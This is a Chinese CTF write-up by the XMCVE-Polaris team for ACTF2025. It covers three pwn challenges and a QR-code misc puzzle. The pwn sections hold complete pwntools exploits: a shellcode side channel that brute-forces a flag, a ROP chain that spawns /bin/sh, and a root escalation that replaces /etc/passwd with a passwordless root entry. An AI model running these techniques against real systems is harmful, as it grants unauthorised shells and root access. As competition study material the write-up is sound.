<!-- 来源：https://blog.xmcve.com/2025/04/27/ACTF2025-Writeup/ ｜ 抓取：2026-10-12 13:11 ｜ 发布：2025-04-27 -->
# ACTF2025 Writeup

> 赛事：2025ACTF ｜ 方向：collections ｜ 原文：https://blog.xmcve.com/2025/04/27/ACTF2025-Writeup/
> 发布日期：2025-04-27 ｜ 抓取日期：2026-10-12
> 用途：本机离线查阅（`kb search --kind cnwp`）。**版权归原作者**，不外发、不再分发。

本次 ACTF2025，我们XMCVE-Polaris战队排名第6。

| 排名 |

| 队伍 |

| 总分 |

| 1 |

| N0wayBack |

| 10501.28 |

| 2 |

| N1STAR |

| 7732 |

| 3 |

| Spirit+ |

| 7557.83 |

| 4 |

| V&N |

| 6581.63 |

| 5 |

| Nepnep |

| 6411.9 |

| 6 |

| XMCVE-Polaris |

| 6219 |

| 7 |

| 0RAYS |

| 5980.67 |

| 8 |

| Ph0t1n1a |

| 5419.58 |

| 9 |

| 0psu3 |

| 5009.8 |

| 10 |

| USTC-NEBULA |

| 4943.4 |

## PWN

### AFL sandbox

sandbox写shellcode，伪造orw shellcode但fuzz没有输出，考虑测信道爆破flag，测试fuzz检测程序在循环时会提示timeout，否则崩溃退出，利用这个输出写测信道爆破脚本拿到flag，程序逻辑：

```cpp
int
 __cdecl 
setup
(
)

{

 
unsigned
 
int
 i
;
 
// [rsp+4h] [rbp-1Ch]

 
int
 err
;
 
// [rsp+8h] [rbp-18h]

 
int
 erra
;
 
// [rsp+8h] [rbp-18h]

 
int
 errb
;
 
// [rsp+8h] [rbp-18h]

 
int
 fd
;
 
// [rsp+Ch] [rbp-14h]

 scmp_filter_ctx ctx
;
 
// [rsp+18h] [rbp-8h]

 
setvbuf
(
stdin
,
 
0LL
,
 
2
,
 
0LL
)
;

 
setvbuf
(
stdout
,
 
0LL
,
 
2
,
 
0LL
)
;

 err 
=
 
setvbuf
(
stderr
,
 
0LL
,
 
2
,
 
0LL
)
;

 
if
 
(
 err 
<
 
0
 
)

 
return
 err
;

 fd 
=
 
open
(
"/tmp/shellcode.bin"
,
 
0
)
;

 
if
 
(
 fd 
<
 
0
 
)

 
return
 fd
;

 shellcode_addr 
=
 
mmap
(
(
void
 
*
)
0x10000
,
 
0x1000uLL
,
 
5
,
 
18
,
 fd
,
 
0LL
)
;

 
if
 
(
 shellcode_addr 
==
 
(
void
 
*
)
-
1LL
 
)

 
return
 
-
1
;

 
if
 
(
 
mmap
(
(
void
 
*
)
0x20000
,
 
0x1000uLL
,
 
3
,
 
50
,
 
-
1
,
 
0LL
)
 
==
 
(
void
 
*
)
-
1LL
 
)

 
return
 
-
1
;

 ctx 
=
 
(
scmp_filter_ctx
)
seccomp_init
(
0LL
)
;

 
if
 
(
 
!
ctx 
)

 
return
 
-
1
;

 
for
 
(
 i 
=
 
0
;
 i 
<=
 
6
;
 
++
i 
)

 
{

 erra 
=
 
seccomp_rule_add
(
ctx
,
 
0x7FFF0000LL
,
 
(
unsigned
 
int
)
allowed_0
[
i
]
,
 
0LL
)
;

 
if
 
(
 erra 
<
 
0
 
)

 
return
 erra
;

 
}

 errb 
=
 
seccomp_load
(
ctx
)
;

 
if
 
(
 errb 
<
 
0
 
)

 
return
 errb
;

 
seccomp_release
(
ctx
)
;

 
return
 
0
;

}

int
 __fastcall __noreturn 
main
(
int
 argc
,
 
const
 
char
 
*
*
argv
,
 
const
 
char
 
*
*
envp
)

{

 
if
 
(
 
setup
(
)
 
)

 
exit
(
-
1
)
;

 
(
(
void
 
(
__fastcall 
*
)
(
_QWORD
,
 
const
 
char
 
*
*
,
 
const
 
char
 
*
*
)
)
shellcode_addr
)
(
(
unsigned
 
int
)
argc
,
 argv
,
 envp
)
;

 
exit
(
0
)
;

}
```

测试靶机flag路径shellcode，出现timout表示路径正确

```python
def
 
test
(
pos
,
char
)
:

 shellcode
=
asm
(
shellcraft
.
open
(
'/home/ctf/flag'
)

 shellcode
+=
asm
(
'''
 .L1:
 cmp rax,4
 jz .L1
 '''
)

 
return
 shellcode
```

通过工作量证明之后即可进行shellcode填写。

Exp

```python
from
 pwn 
import
 
*

import
 hashlib

from
 itertools 
import
 
*

from
 string 
import
 
*

context
.
log_level 
=
 
'debug'

DIFFICULTY_POW 
=
 
12

context
.
arch
=
'amd64'

def
 
nc
(
data
)
:

 
if
 
':'
 
in
 data
:

 sym 
=
 
':'

 
else
:

 sym 
=
 
' '

 address 
=
 data
.
split
(
sym
)
[
-
2
]

 port 
=
 
int
(
data
.
split
(
sym
)
[
-
1
]
.
strip
(
)
)

 
print
(
'地址:'
,
 address
)

 
print
(
'端口:'
,
 port
)

 sh 
=
 remote
(
address
,
 port
)

 
return
 sh

def
 
is_valid
(
digest
)
:

 zeros 
=
 
"0"
 
*
 DIFFICULTY_POW
 bits 
=
 
""
.
join
(
bin
(
i
)
[
2
:
]
.
zfill
(
8
)
 
for
 i 
in
 digest
)

 
return
 bits
[
:
DIFFICULTY_POW
]
 
==
 zeros

# Proof of Work

def
 
PoW
(
sh
)
:

 LEN 
=
 
len
(
'solve this: sha256('
)

 proof 
=
 sh
.
recvline_contains
(
b'solve this:'
)
[
LEN
:
LEN
+
8
]

 
print
(
proof
)

 table 
=
 ascii_letters 
+
 digits 
 
for
 i 
in
 product
(
table
,
 repeat
=
4
)
:

 ans 
=
 
''
.
join
(
i
)
.
encode
(
)

 t 
=
 hashlib
.
sha256
(
proof 
+
 ans
)
.
digest
(
)

 
if
 is_valid
(
t
)
:

 
print
(
ans
)

 
return
 ans

def
 
orw
(
pos
,
char
)
:

 addr
=
0x20000

 shellcode
=
asm
(
shellcraft
.
open
(
'/home/ctf/flag'
)
+
shellcraft
.
read
(
4
,
addr
,
0x50
)
)

 shellcode
+=
asm
(
'''

 mov dl,[rsi+{}]
 cmp dl,{}
 jbe $

 '''
.
format
(
pos
,
char
)
)

 
return
 shellcode 

def
 
pwn
(
pos
,
char
)
:

 data 
=
 
'nc 61.147.171.105 58873'

 sh 
=
 nc
(
data
)

 sh
.
sendline
(
PoW
(
sh
)
)

 addr
=
0x20000

 hex_shellcode 
=
 orw
(
pos
,
char
)
.
hex
(
)

 chunk_size 
=
 
32
 

 sh
.
recvuntil
(
"> \n"
)

 
for
 i 
in
 
range
(
0
,
 
len
(
hex_shellcode
)
,
 chunk_size
)
:

 chunk 
=
 hex_shellcode
[
i
:
i
+
chunk_size
]

 sh
.
send
(
chunk
)

 sh
.
send
(
"\n"
)

 sh
.
recvuntil
(
"> \n"
)

 sh
.
send
(
"\n"
)

 sh
.
recvuntil
(
"/tmp/shellcode.bin\n"
)

 
try
:

 a
=
sh
.
recv
(
timeout
=
50
)

 
print
(
a
)

 
if
 
b"Timeout"
 
not
 
in
 a
:

 sh
.
close
(
)

 
return
 
False

 
else
:

 sh
.
close
(
)

 
return
 
True

 
except
 KeyboardInterrupt
:

 exit
(
0
)

i 
=
 
0

flag 
=
 
''

while
 
True
:

 l 
=
 
0x20

 r 
=
 
0x7f

 
while
 l 
<
 r
:

 m 
=
 
(
l 
+
 r
)
 
//
 
2

 
if
 pwn
(
i
,
 m
)
:

 r 
=
 m
 
else
:

 l 
=
 m 
+
 
1

 flag 
+=
 
chr
(
l
)

 log
.
info
(
flag
)

 i 
+=
 
1
```

### only read

程序是一个没有泄漏的栈溢出。

```cpp
int
 __fastcall 
main
(
int
 argc
,
 
const
 
char
 
*
*
argv
,
 
const
 
char
 
*
*
envp
)

{

 _BYTE buf
[
128
]
;
 
// [rsp+0h] [rbp-80h] BYREF

 
read
(
0
,
 buf
,
 
0x800uLL
)
;

 
return
 
0
;

}
```

找到两处 gadget ，组合一下即可实现可控的函数调用。

第一处位于程序基地址

```x86asm
0x40111c: add DWORD PTR [rbp-0x3d], ebx; nop; ret;
```

第二处位于libc地址，该地址可以由 0x40111c 地址对栈上的 main 函数的返回地址 __libc_start_main+139 进行两次偏移后稳定得到

```x86asm
0x323b3:
 mov rsi, [rbp-0x98]
 mov rdi, [rbp-0x90]
 xor edx, edx
 mov [rbp+0x18], eax
 mov rax, [rbp-0x68]
 lea rsp, [rbp-0x28]
 pop rbx
 pop r12
 pop r13
 pop r14
 pop r15
 pop rbp
 jmp rax
```

脚本如下

```python
#!/usr/bin/env python3

# -*- coding:utf-8 -*-

from
 pwn 
import
 
*

context
.
clear
(
arch
=
'amd64'
,
 os
=
'linux'
,
 log_level
=
'debug'
)

sh 
=
 remote
(
'1.95.126.42'
,
 
9999
)

sh
.
recvuntil
(
b'-mb26 '
)

resource
=
sh
.
recvn
(
len
(
"pvryxuxir"
)
)

token 
=
 subprocess
.
run
(
[
"hashcash"
,
 
"-mb26"
,
 resource
]
,
 capture_output
=
True
,
 text
=
True
)
.
stdout
.
strip
(
)

sh
.
recv
(
)

sh
.
sendline
(
token
.
encode
(
)
)

sh
.
recvuntil
(
b'challenge~\n'
)

sh
.
send
(
cyclic
(
128
)
 
+
 p64
(
0x404f00
-
0x18
)
 
+
 p64
(
0x401142
)
)

time
.
sleep
(
1
)

sh
.
send
(
cyclic
(
136
)
 
+
 p64
(
0x401050
)
 
+
 flat
(
{
24
:
p64
(
0x404e00
)
,
 
16
:
p64
(
0
)
,
 
64
:
p64
(
0x40111c
)
,
 
128
:
p64
(
0xbcb7d
)
,
 
168
:
p64
(
0x404ec5
)
}
,
 length
=
0xb0
,
filler
=
b'\0'
)
 
+
 p64
(
0x40115E
)
 
+
 p64
(
0x000000000040111d
)
 
+
 p64
(
0
)
 
+
 p64
(
0x000000000040111d
)
 
+
 p64
(
0x404e80
)
 
+
 p64
(
0x000000000040115d
)
)

time
.
sleep
(
1
)

sh
.
send
(
cyclic
(
128
)
 
+
 p64
(
0x404ec4
)
 
+
 p64
(
0x40111c
)
 
+
 p64
(
0x40111c
)
 
+
 p64
(
0x401136
)
)

time
.
sleep
(
1
)

sh
.
send
(
cyclic
(
128
)
 
+
 p64
(
0x404ec4
)
 
+
 p64
(
0x40115E
)
 
*
 
0x10
 
+
 p64
(
0x401136
)
)

time
.
sleep
(
1
)

sh
.
send
(
b'/bin/sh\0'
 
+
 cyclic
(
120
)
 
+
 p64
(
0x404fa0
)
 
+
 p8
(
0xb3
)
)

time
.
sleep
(
1
)

sh
.
interactive
(
)
```

### arandom

正常检查权限发现，这里是可写的

所以当前目录下的所有文件都可以mv，那么直接把 etc 文件夹改名

新建一个 etc 文件夹，创建一个新 passwd 文件，直接 su 提权

```bash
mv
 /etc /111

mkdir
 /etc

echo
 
'root::0:0:root:/root:/bin/bash'
 
>
 /etc/passwd

su
 root
```

## MISC

### QQQRcode

先完成第一步验证工作量代码

```python
from
 pwn 
import
 
*

import
 hashlib

import
 itertools

import
 string

import
 re

io 
=
 remote
(
'1.95.71.197'
,
 
9999
)

def
 
find_prefix
(
target_hash
,
 suffix
,
 length
=
4
)
:

 charset 
=
 string
.
ascii_letters 
+
 string
.
digits 
+
 
"!@#$%^&*()"

 
for
 prefix_tuple 
in
 itertools
.
product
(
charset
,
 repeat
=
length
)
:

 prefix 
=
 
''
.
join
(
prefix_tuple
)

 combined 
=
 prefix 
+
 suffix
 hash_result 
=
 hashlib
.
sha256
(
combined
.
encode
(
)
)
.
hexdigest
(
)

 
if
 hash_result 
==
 target_hash
:

 
return
 prefix
 
return
 
None

response 
=
 io
.
recvuntil
(
b'\n'
)

match
 
=
 re
.
search
(
r'\+([a-zA-Z0-9+/=]+)\)\s*==\s*([a-f0-9]+)'
,
 response
.
decode
(
)
)

if
 
match
:

 part1 
=
 
match
.
group
(
1
)

 part2 
=
 
match
.
group
(
2
)

 
print
(
"哈希值："
 
+
 part1
)

 
print
(
"后缀为："
 
+
 part2
)

 prefix 
=
 find_prefix
(
part2
,
 part1
)

 
if
 prefix
:

 
print
(
f"找到匹配的前缀：
{
prefix
}
"
)

 
else
:

 
print
(
"未找到匹配的前缀"
)

 response1 
=
 io
.
recvuntil
(
b'XXXX:'
)

 io
.
sendline
(
prefix
)

 next_response 
=
 io
.
recvline
(
)

 
print
(
"答案为"
+
 next_response
.
decode
(
)
)

io
.
interactive
(
)
```

完成二维码生成函数，注意box_size和border的设置，方便之后矩阵的转化

```python
def
 
generate_three_qr_codes
(
)
:

 filenames 
=
 
[
]

 chars 
=
 
[
'Azure'
,
 
'Assassin'
,
 
'Alliance'
]

 
for
 i
,
 char 
in
 
enumerate
(
chars
)
:

 filename 
=
 
f"qr_
{
char
}
.png"

 qr 
=
 qrcode
.
QRCode
(

 version
=
1
,

 error_correction
=
qrcode
.
constants
.
ERROR_CORRECT_L
,

 box_size
=
1
,

 border
=
0
,

 
)

 qr
.
add_data
(
char
)

 qr
.
make
(
fit
=
True
)

 
 img 
=
 qr
.
make_image
(
fill
=
'black'
,
 back_color
=
'white'
)

 img
.
save
(
filename
)

 filenames
.
append
(
filename
)

 
 
return
 filenames
```

二维码转成二维矩阵

```python
def
 
read_qr_pixels_to_matrix
(
filename
)
:

 img 
=
 Image
.
open
(
filename
)

 img 
=
 img
.
convert
(
'1'
)
 
 pixels 
=
 np
.
array
(
img
)

 binary_matrix 
=
 
(
pixels 
==
 
0
)
.
astype
(
int
)
 
# 黑色为 0，白色为 1

 
print
(
"Decoded 21x21 Matrix from QR code:"
)

 
for
 row 
in
 binary_matrix
:

 
print
(
row
)
 
# 打印每一行

 
 
return
 binary_matrix
```

front 投影 ：从 z 轴方向查看三维矩阵，生成二维图像。

front 投影 ：从 z 轴方向查看三维矩阵，生成二维图像。

left 投影 ：从 x 轴方向查看三维矩阵，生成二维图像。

left 投影 ：从 x 轴方向查看三维矩阵，生成二维图像。

top 投影 ：从 y 轴方向查看三维矩阵，生成二维图像。

top 投影 ：从 y 轴方向查看三维矩阵，生成二维图像。

front 投影对应字符 Azure 。

front 投影对应字符 Azure 。

left 投影对应字符 Assassin 。

left 投影对应字符 Assassin 。

top 投影对应字符 Alliance 。

top 投影对应字符 Alliance 。

得到三个独立的二维码之后，我们使用将三个二维码分别作为新的“三维码”的前、左、顶三个面，并转化为字符串。虽然说这样不够严谨，0索引列的二维码点位会存在多点

的情况，但是经过本地测试是可以扫出来的，只能说二维码的包容性还是太好了。

```python
# 将投影矩阵合并为一个 21x21x21 的三维矩阵

def
 
create_3d_matrix
(
front
,
 left
,
 top
)
:

 
"""
 将三个投影合并成一个 21x21x21 的三维矩阵。
 :param front: 从 `x` 和 `y` 轴的投影。
 :param left: 从 `x` 和 `z` 轴的投影。
 :param top: 从 `y` 和 `z` 轴的投影。
 :return: 21x21x21 的三维矩阵。
 """

 matrix 
=
 np
.
zeros
(
(
21
,
 
21
,
 
21
)
,
 dtype
=
int
)

 
 
# 将 front 投影放入 `x` 和 `y` 层

 
for
 x 
in
 
range
(
21
)
:

 
for
 y 
in
 
range
(
21
)
:

 matrix
[
x
]
[
y
]
[
0
]
 
=
 front
[
x
]
[
y
]
 
# 将 front 投影放入第一个 z 层

 
# matrix[x][y][-1] = front[x][y] # 将 front 投影放入第一个 z 层

 
 
# 将 left 投影放入 `x` 和 `z` 层

 
for
 x 
in
 
range
(
21
)
:

 
for
 z 
in
 
range
(
21
)
:

 matrix
[
x
]
[
0
]
[
z
]
 
=
 left
[
x
]
[
z
]

 
# matrix[x][-1][z] = left[x][z] # 将 left 投影放入第一个 y 层

 
 
# 将 top 投影放入 `y` 和 `z` 层

 
for
 y 
in
 
range
(
21
)
:

 
for
 z 
in
 
range
(
21
)
:

 matrix
[
0
]
[
y
]
[
z
]
 
=
 top
[
y
]
[
z
]

 
# matrix[-1][y][z] = top[y][z] # 将 top 投影放入第一个 x 层

 
 
return
 matrix
 

def
 
three_dim_matrix_to_binary
(
matrix
)
:

 
if
 matrix
.
ndim 
!=
 
3
:

 
raise
 ValueError
(
"输入必须是一个三维矩阵"
)

 
 
# 将矩阵元素转换为 1 或 0，True -> 1, False -> 0

 binary_data 
=
 
(
matrix 
==
 
1
)
.
astype
(
int
)
.
flatten
(
)

 
 
# 将数字数组转换为二进制字符串

 binary_str 
=
 
''
.
join
(
map
(
str
,
 binary_data
)
)

 
 
return
 binary_str
```

但是我们后来发现这样子满足不了答案1的个数小于390的要求，所以我们对原先的三维码进行一个修补：遍历所有非前、左、顶三个面的点，若其投影在前、左、顶三个面上的点都为1，则我们将三个点从三个面上合并到中心，这样就节省了大量点数，经测试通过了check，省到了346个点，

```python
def
 
create_3d_matrix
(
front
,
 left
,
 top
)
:

 
"""
 将三个投影合并成一个 21x21x21 的三维矩阵。
 :param front: 从 `x` 和 `y` 轴的投影。
 :param left: 从 `x` 和 `z` 轴的投影。
 :param top: 从 `y` 和 `z` 轴的投影。
 :return: 21x21x21 的三维矩阵。
 """

 matrix 
=
 np
.
zeros
(
(
21
,
 
21
,
 
21
)
,
 dtype
=
int
)

 
 
# 将 front 投影放入 `x` 和 `y` 层

 
for
 x 
in
 
range
(
21
)
:

 
for
 y 
in
 
range
(
21
)
:

 matrix
[
x
]
[
y
]
[
0
]
 
=
 front
[
x
]
[
y
]
 
# 将 front 投影放入第一个 z 层

 
# matrix[x][y][-1] = front[x][y] # 将 front 投影放入第一个 z 层

 
 
# 将 left 投影放入 `x` 和 `z` 层

 
for
 x 
in
 
range
(
21
)
:

 
for
 z 
in
 
range
(
21
)
:

 matrix
[
x
]
[
0
]
[
z
]
 
=
 left
[
x
]
[
z
]

 
# matrix[x][-1][z] = left[x][z] # 将 left 投影放入第一个 y 层

 
 
# 将 top 投影放入 `y` 和 `z` 层

 
for
 y 
in
 
range
(
21
)
:

 
for
 z 
in
 
range
(
21
)
:

 matrix
[
0
]
[
y
]
[
z
]
 
=
 top
[
y
]
[
z
]

 
# matrix[-1][y][z] = top[y][z] # 将 top 投影放入第一个 x 层

 
 
for
 x 
in
 
range
(
1
,
21
)
:

 
for
 y 
in
 
range
(
1
,
21
)
:

 
for
 z 
in
 
range
(
1
,
21
)
:

 
if
 matrix
[
x
]
[
y
]
[
0
]
 
and
 matrix
[
x
]
[
0
]
[
z
]
 
and
 matrix
[
0
]
[
y
]
[
z
]
==
1
:

 matrix
[
x
]
[
y
]
[
z
]
=
1

 matrix
[
x
]
[
y
]
[
0
]
=
0

 matrix
[
x
]
[
0
]
[
z
]
=
0

 matrix
[
0
]
[
y
]
[
z
]
=
0

 
return
 matrix
```

然后将这串字符串交给服务器即可得到flag，完整exp

```python
from
 pwn 
import
 
*

import
 hashlib

import
 itertools

import
 string

import
 re

import
 qrcode

import
 numpy 
as
 np

from
 PIL 
import
 Image

io 
=
 remote
(
'1.95.71.197'
,
 
9999
)

def
 
find_prefix
(
target_hash
,
 suffix
,
 length
=
4
)
:

 charset 
=
 string
.
ascii_letters 
+
 string
.
digits 
+
 
"!@#$%^&*()"

 
for
 prefix_tuple 
in
 itertools
.
product
(
charset
,
 repeat
=
length
)
:

 prefix 
=
 
''
.
join
(
prefix_tuple
)

 combined 
=
 prefix 
+
 suffix
 hash_result 
=
 hashlib
.
sha256
(
combined
.
encode
(
)
)
.
hexdigest
(
)

 
if
 hash_result 
==
 target_hash
:

 
return
 prefix
 
return
 
None

# 生成二维码并保存为 PNG 文件

def
 
generate_three_qr_codes
(
)
:

 filenames 
=
 
[
]

 chars 
=
 
[
'Azure'
,
 
'Assassin'
,
 
'Alliance'
]

 
for
 i
,
 char 
in
 
enumerate
(
chars
)
:

 filename 
=
 
f"qr_
{
char
}
.png"

 qr 
=
 qrcode
.
QRCode
(

 version
=
1
,

 error_correction
=
qrcode
.
constants
.
ERROR_CORRECT_L
,

 box_size
=
1
,

 border
=
0
,

 
)

 qr
.
add_data
(
char
)

 qr
.
make
(
fit
=
True
)

 
 img 
=
 qr
.
make_image
(
fill
=
'black'
,
 back_color
=
'white'
)

 img
.
save
(
filename
)

 filenames
.
append
(
filename
)

 
 
return
 filenames

# 读取二维码图像并转换为 21x21 二进制矩阵

def
 
read_qr_pixels_to_matrix
(
filename
)
:

 img 
=
 Image
.
open
(
filename
)

 img 
=
 img
.
convert
(
'1'
)
 
# 转换为黑白（1位）图像

 pixels 
=
 np
.
array
(
img
)

 
 
# 黑色像素为 0，白色像素为 1

 binary_matrix 
=
 
(
pixels 
==
 
0
)
.
astype
(
int
)

 
 
return
 binary_matrix

# 将投影矩阵合并为一个 21x21x21 的三维矩阵

def
 
create_3d_matrix
(
front
,
 left
,
 top
)
:

 
"""
 将三个投影合并成一个 21x21x21 的三维矩阵。
 :param front: 从 `x` 和 `y` 轴的投影。
 :param left: 从 `x` 和 `z` 轴的投影。
 :param top: 从 `y` 和 `z` 轴的投影。
 :return: 21x21x21 的三维矩阵。
 """

 matrix 
=
 np
.
zeros
(
(
21
,
 
21
,
 
21
)
,
 dtype
=
int
)

 
 
# 将 front 投影放入 `x` 和 `y` 层

 
for
 x 
in
 
range
(
21
)
:

 
for
 y 
in
 
range
(
21
)
:

 matrix
[
x
]
[
y
]
[
0
]
 
=
 front
[
x
]
[
y
]
 
# 将 front 投影放入第一个 z 层

 
# matrix[x][y][-1] = front[x][y] # 将 front 投影放入第一个 z 层

 
 
# 将 left 投影放入 `x` 和 `z` 层

 
for
 x 
in
 
range
(
21
)
:

 
for
 z 
in
 
range
(
21
)
:

 matrix
[
x
]
[
0
]
[
z
]
 
=
 left
[
x
]
[
z
]

 
# matrix[x][-1][z] = left[x][z] # 将 left 投影放入第一个 y 层

 
 
# 将 top 投影放入 `y` 和 `z` 层

 
for
 y 
in
 
range
(
21
)
:

 
for
 z 
in
 
range
(
21
)
:

 matrix
[
0
]
[
y
]
[
z
]
 
=
 top
[
y
]
[
z
]

 
# matrix[-1][y][z] = top[y][z] # 将 top 投影放入第一个 x 层

 
 
for
 x 
in
 
range
(
1
,
21
)
:

 
for
 y 
in
 
range
(
1
,
21
)
:

 
for
 z 
in
 
range
(
1
,
21
)
:

 
if
 matrix
[
x
]
[
y
]
[
0
]
 
and
 matrix
[
x
]
[
0
]
[
z
]
 
and
 matrix
[
0
]
[
y
]
[
z
]
==
1
:

 matrix
[
x
]
[
y
]
[
z
]
=
1

 matrix
[
x
]
[
y
]
[
0
]
=
0

 matrix
[
x
]
[
0
]
[
z
]
=
0

 matrix
[
0
]
[
y
]
[
z
]
=
0

 
return
 matrix

# 将三维矩阵转换为二进制字符串

def
 
three_dim_matrix_to_binary
(
matrix
)
:

 
if
 matrix
.
ndim 
!=
 
3
:

 
raise
 ValueError
(
"输入必须是一个三维矩阵"
)

 
 
# 将矩阵元素转换为 1 或 0，True -> 1, False -> 0

 binary_data 
=
 
(
matrix 
==
 
1
)
.
astype
(
int
)
.
flatten
(
)

 
 
# 将数字数组转换为二进制字符串

 binary_str 
=
 
''
.
join
(
map
(
str
,
 binary_data
)
)

 
 
return
 binary_str

response 
=
 io
.
recvuntil
(
b'\n'
)

match
 
=
 re
.
search
(
r'\+([a-zA-Z0-9+/=]+)\)\s*==\s*([a-f0-9]+)'
,
 response
.
decode
(
)
)

if
 
match
:

 part1 
=
 
match
.
group
(
1
)

 part2 
=
 
match
.
group
(
2
)

 
print
(
"哈希值："
 
+
 part1
)

 
print
(
"后缀为："
 
+
 part2
)

 prefix 
=
 find_prefix
(
part2
,
 part1
)

 
if
 prefix
:

 
print
(
f"找到匹配的前缀：
{
prefix
}
"
)

 
else
:

 
print
(
"未找到匹配的前缀"
)

 response1 
=
 io
.
recvuntil
(
b'XXXX:'
)

 io
.
sendline
(
prefix
)

 next_response 
=
 io
.
recvline
(
)

 
print
(
"答案为"
+
 next_response
.
decode
(
)
)

 filenames 
=
 generate_three_qr_codes
(
)

 
 matrices 
=
 
[
]

 
for
 filename 
in
 filenames
:

 matrix 
=
 read_qr_pixels_to_matrix
(
filename
)

 matrices
.
append
(
matrix
)

 
 three_dim_matrix 
=
 create_3d_matrix
(
matrices
[
1
]
,
matrices
[
2
]
,
matrices
[
0
]
)

 result 
=
 three_dim_matrix_to_binary
(
three_dim_matrix
)
.
encode
(
)

 
 response2 
=
 io
.
recvuntil
(
b'data:'
)

 
print
(
result
)

 io
.
sendline
(
result
)

 
print
(
io
.
recvline
(
)
)

 
print
(
result
.
count
(
b"1"
)
)

io
.
interactive
(
)
```

经测试通过check的字符串

```bash
1111111011111011111111000000000000010000011000000000000000000001000000000000010010011000000000000010001011000000000000000000011000000000000000100010000000000111000000001000000000000000000110000000100000000000001000000000000000111100000000101000000000100000000000000000010010000000000000000011111000010001001000000101000000000000000000101000000000100011000001000001000010000000001000000001010001000001000000000000110000001101111001100011000001000000000010000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001000000000000000000000000000000000000000000000000000000000000000010000000000000000000000000000000000000000000000010000000000000000000000000000000000000000000000001000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000011000000000000000000010000000000000000000000010000000000000000000001000000000000000000000100000000000000000000000000000000000000000000000000010000000000000000000000000000000000000000000000000000000001000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001000000000000000000000000000000000000000000000000000100000000000000000000001000000000000000000010000000000000000000000001000000000000000000001000000000000000001000000000000000000000000001000000000000000000010000000000000000000000001000000000000000000000000000000000000000100000000000000000000000000000000000000000000000010000000001000000000000000000000000000000000010000000000000010000000000000000000000000000000000000000000000000000001000000000000000000000000000000000000000000000000000000000010000000000000000000000010000000000000000100000000000000000000000001000000000000000000001000000000000000001010000000000000000000000000100000000000000000000001000000000000000010000000000000000000000000000000000000000001000000000000000000000000000000000000000000000000000000010000000000000000000000000000000000100000000000000000000000000100000000000000001000000000000000000000000000001000000000000000000000000000000000000000000000000000010000000001000000000000000000000000000000000010000000000000000000000000001000000000000000000001000000000000010000010000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000010000000000000000000000000000000000000000000000000000000000000000000000000000000001000000000000000000000000000000000000000000001000000000000000000000000000000000000000000100000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001000000001000000000000000010000000001000000000000000000000010000000000000000100000000000000000001000000000000000000000000000000010000000100000000000000000000000000000000000000000000010000000000000000000000000000000000000000000000000001000000000000000000000000000000000000100000000000000000000000000000000010000000000000000000000000000001000000000000000000000000000010000000000000000000100000000000000000001000000000000000000100001000000000000000000000000000000101000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000010000000001000000000000000000001000000000000000000001000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001100000100000001010100000000010000000000000000000000000000000000000000000000000000000000000000000000000000000001000000000000000010000000000000000000000000001000000000000000000000000000000000001000000000000000000000000000000000000000000000000000000000000000000000000100000000000000000000000000000000000000000000000000000000000000000000000000100000000000000000000000000001000000000000000000000000000000000000000000000000000000000000000000000000100000100100001010010000000000000000000000000000000000000100000000000010000000000000000000000001000000000000000001000000000000000000000000000000000000000000000000000000000000000000000000000010000000000000000000000000000000000000000000000000000000000000000010000000000000000000000000000100000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000100000000000000001000000000000000000000000000000000000000000000000100000000000101000000000000000000000000001000000000000000000000000000000000000000000000000000000000000000000010000000000000000000000000001001000000000000000000000100000000000000000000000000000000000000000001000000000000000000010000000000000000000000000000000000000000000000000000000000000000000000000100000000000000000000000000000000000000000000000001000000000000000000000000000000000000000001000000000000000000000000000000000000000001100000000000000101100000000000000000000000000000000000000010000000000001000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000100000000000000000000010000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000010000000000000000000000000000000000010000000000000000000001000000000000000001000000000000000000000000000000000000000001000000100010000000001000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001000000000000000000000000000000000000000000000000000100000000000000000000000000000000000000000000000000000000000000000000000000000000000000010000000000000100000000000000000000000001000000000000000000000000000000000000000000000000000000000000000000000000000001000000000000000000001000000000000000000000000000000000000110000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001000000000000000000000000000000000000010000000000000000000000100000000000000000000010000000000000000001000000001000000000000000000000000000000000000000000000000010000000000000000000000000000000001000000000000000000000000000000000000000000000000000000000000001110000000000000000000000000000001000000000000000000000010000000000000000000000001001000000000000000000000000000010000000000000000010000000000000000000000000000000000000000001000000000000001000000000000000000000000000000000000000000000000000000000000000000000000000000000100000000000000000000000001000000000000000000000000000000000000000000000000000000000000000100000000000000000000000000000000000001000000000000000000000000000000000000000001000000000000000111000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001000000000000000000000000000000000000001000000000000000000000000001000000000000000000000000001000000000000000000000000001000000000000000000000000000010000000000000000000000000000000000000010000000000000000000000000000001000000000000000000001000000000000000000000000000000000000000000000000000000100000001001101010000000000000000000000000000000000000000000000000000010000000000100000000000000000000000000100000000000000000000000001000000000000000000000000000000000000000000000000000000000000000000000000001000000000000000000000000000000000000000000000000001000000000000000000000000000000000000000000000000000000000000001000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000010000000000000000001001000011001000000000000000000000000000001000000000000000000000000000000000000100001000000000000000000000000000000000000000000000000000100000000000000000000000000000000000000000000000000000000000000000000000000000100000000000000000000000000000000000001000000000000000000000000000000000000000000000000000000000000000000000000000001000000010000000000000000000000000000000000000000000001000000000000000000000000000000000000000000000000000000001000000000100100000000000000000000000000000000000000000000001000000000000010000000000000000000000000010000000000000000000000001000000000000000000000000000000000000000000000000000000000000001000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000100000000000000000000000000000000000000001000000000000000000000000000000000000000010000000000000000000000001000000000000000000000010000000000001000000010100000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000010000000000000000000000000000000